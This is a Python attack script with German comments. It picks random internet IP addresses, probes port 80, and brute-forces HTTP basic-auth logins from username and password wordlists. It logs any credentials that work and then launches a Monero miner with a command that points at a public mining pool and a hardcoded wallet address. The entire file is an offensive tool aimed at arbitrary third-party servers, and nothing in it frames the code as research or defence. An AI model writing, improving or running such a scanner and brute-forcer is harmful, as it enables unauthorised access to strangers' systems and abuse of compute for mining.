#!/usr/bin/python3
# -*- coding: utf-8 -*-

import requests
import random
import time
import sys
import os
import socket

def log_success(url, username, password, wallet_address, filename='successful_brute_force.txt'):
    # Schreibt den Erfolg in die Log-Datei
    with open(filename, 'a') as file:
        file.write(f"[SUCCESS] Zugriff auf {url} mit Nutzer: {username}, Passwort: {password}, Wallet:
{wallet_address}\n")

def brute_force(url, username, password, wallet_address, log_file='successful_brute_force.txt'):
    try:
        # Versuche, auf den Server zuzugreifen
        response = requests.get(url, auth=(username, password), timeout=5)

        # Überprüfe, ob der Zugriff erfolgreich war
        if response.status_code == 200:
            print(f"[SUCCESS] Zugriff auf {url} mit Nutzer: {username}, Passwort: {password}")

            # Loggt den Erfolg
            log_success(url, username, password, wallet_address, log_file)

            # Starte den Monero-Miner
            start_miner(wallet_address, username, password)

        else:
            print(f"[FAILURE] Zugriff auf {url} mit Nutzer: {username}, Passwort: {password}")

    except requests.exceptions.Timeout:
        print(f"[TIMEOUT] Zugriff auf {url} mit Nutzer: {username}, Passwort: {password} (Timeout)")
    except Exception as e:
        print(f"[ERROR] Fehler beim Zugriff auf {url}: {str(e)}")

def start_miner(wallet_address, username, password):
    # Starte den Monero-Miner
    miner_command = f"./monero-miner -o stratum+tcp://xmr.pool.minergate.com:45700 -u {wallet_address} -p x"
    print(f"[MINER] Miner gestartet mit: {miner_command}")
    os.system(miner_command)

def generate_random_ip():
    # Erstelle eine zufällige IP-Adresse
    return socket.inet_ntoa(bytes([random.randint(1, 255) for _ in range(4)]))

def check_ip_availability(ip):
    # Überprüfe, ob die IP erreichbar ist
    try:
        socket.gethostbyaddr(ip)
        return True
    except socket.herror:
        return False

def create_random_server_urls(num_servers=5):
    servers = []
    for _ in range(num_servers):
        # Generiere eine zufällige IP-Adresse
        ip = generate_random_ip()

        # Überprüfe, ob die IP erreichbar ist
        if check_ip_availability(ip):
            # Verwende TCP-Port 80 (HTTP) für die Prüfung
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(2)
                s.connect((ip, 80))
                s.close()
                servers.append(f"http://{ip}")
            except:
                pass
    return servers

def main():
    # Download der benötigten Abhängigkeiten
    os.system("apt update && apt install -y python3-pip python3-dev curl wget")
    os.system("pip3 install requests")

    # Dateien mit den Benutzernamen und Passwörtern
    username_file = 'Bruteforce/username1.txt'
    password_file = 'Bruteforce/password1.txt'

    # Lesen der Dateien
    with open(username_file, 'r') as file:
        usernames = [line.strip() for line in file if line.strip()]

    with open(password_file, 'r') as file:
        passwords = [line.strip() for line in file if line.strip()]

    # Erstelle eine Liste mit erreichbaren Server-IPs
    servers = create_random_server_urls()

    # Testen aller Kombinationen auf allen erreichbaren IPs
    for username in usernames:
        for password in passwords:
            for server in servers:
                # Bruteforce-Angriff auf die IP
                brute_force(server, username, password,
'46ZaUtD1GHHBpo1rGgbSnCNGY6M88KAGCgfzf7vjyiz4HX53nab5JJrdpVRP15Vr8kPpxmH7UyCUZ3Z2qarSUhut3nS6Tcf')
                time.sleep(1)  # Um nicht zu viele Anfragen zu senden

if __name__ == "__main__":
    main()
